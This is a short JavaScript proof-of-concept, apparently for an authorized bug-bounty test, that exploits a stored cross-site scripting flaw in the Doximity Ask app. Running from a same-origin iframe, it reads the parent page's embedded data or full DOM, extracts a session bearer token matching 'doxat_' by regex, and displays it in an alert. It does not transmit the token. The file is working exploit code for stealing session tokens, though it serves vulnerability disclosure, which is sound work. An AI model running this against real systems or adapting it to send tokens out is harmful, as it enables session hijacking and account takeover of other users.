/* Doximity Ask stored-XSS PoC loader (authorized HackerOne staging test).
   Runs inside an iframe srcdoc subframe (same-origin as the Ask app).
   Reads the victim's session bearer token from the parent page and shows it
   in a local alert() dialog ONLY. Nothing is transmitted anywhere. */
(function () {
  try {
    var el = parent.document.getElementById('__NUXT_DATA__');
    var txt = el ? el.textContent : new XMLSerializer().serializeToString(parent.document);
    var m = txt.match(/doxat_[A-Za-z0-9_]+/);
    parent.alert('Doximity Ask stored XSS \u2014 cross-user token read\n\n' + (m ? m[0] : '(token not found)'));
  } catch (e) {
    parent.alert('PoC error: ' + e.message);
  }
})();
